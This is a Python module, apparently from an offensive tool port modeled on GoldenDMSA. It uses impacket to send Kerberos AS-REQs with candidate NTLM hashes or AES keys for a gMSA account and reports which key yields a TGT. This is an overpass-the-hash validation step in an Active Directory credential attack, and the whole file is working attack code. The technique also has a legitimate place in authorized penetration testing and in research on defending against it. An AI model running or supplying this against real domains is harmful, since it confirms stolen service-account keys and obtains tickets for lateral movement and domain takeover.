"""
Online verification of candidate keys against a Kerberos KDC.

Sends AS-REQs with PA-ENC-TIMESTAMP pre-authentication for every candidate
key, replicating the OverPassTheHash validation loop of the GoldenDMSA C#
tool: a key that yields a TGT (instead of KDC_ERR_PREAUTH_FAILED) is the
correct password/key for the target principal.
"""

from impacket.krb5 import constants
from impacket.krb5.types import Principal

try:
    from impacket.krb5.kerberosv5 import getKerberosTGT, KerberosError
except ImportError:
    # impacket <= 0.12
    from impacket.krb5.kerberos import getKerberosTGT, KerberosError

KDC_ERR_PREAUTH_FAILED = 24


def verify_candidate(
    username: str, domain: str, key_hex: str, key_type: str, dc_ip: str
) -> bool:
    """
    Attempts a Kerberos AS-REQ for the principal with the candidate key.

    Args:
        username: gMSA sAMAccountName, ending with "$" (e.g. "svc_sql$")
        domain: Domain name (Kerberos realm)
        key_hex: Candidate key (hex): AES-256/AES-128 key or NTLM hash
        key_type: One of "aes256", "aes128", "ntlm"
        dc_ip: Domain controller IP (KDC)

    Returns:
        True if the KDC granted a TGT (correct candidate), False if the
        KDC replied with KDC_ERR_PREAUTH_FAILED (wrong candidate)

    Raises:
        ValueError: the KDC rejected the request for another reason
        OSError: the KDC could not be reached
    """
    if key_type not in ("aes256", "aes128", "ntlm"):
        raise ValueError(f"Unsupported key type for verification: {key_type}")

    # type must be passed as a keyword: Principal's second positional
    # argument is default_realm
    user_name = Principal(
        username, type=constants.PrincipalNameType.NT_PRINCIPAL.value
    )

    try:
        if key_type == "ntlm":
            getKerberosTGT(
                clientName=user_name,
                password="",
                domain=domain,
                lmhash="",
                nthash=key_hex,
                aesKey="",
                kdcHost=dc_ip,
            )
        else:
            getKerberosTGT(
                clientName=user_name,
                password="",
                domain=domain,
                lmhash="",
                nthash="",
                aesKey=key_hex,
                kdcHost=dc_ip,
            )
        return True
    except KerberosError as ex:
        if ex.getErrorCode() == KDC_ERR_PREAUTH_FAILED:
            return False
        raise ValueError(
            f"KDC rejected the AS-REQ: {ex.getErrorCode()} ({ex.getErrorString()})"
        ) from ex
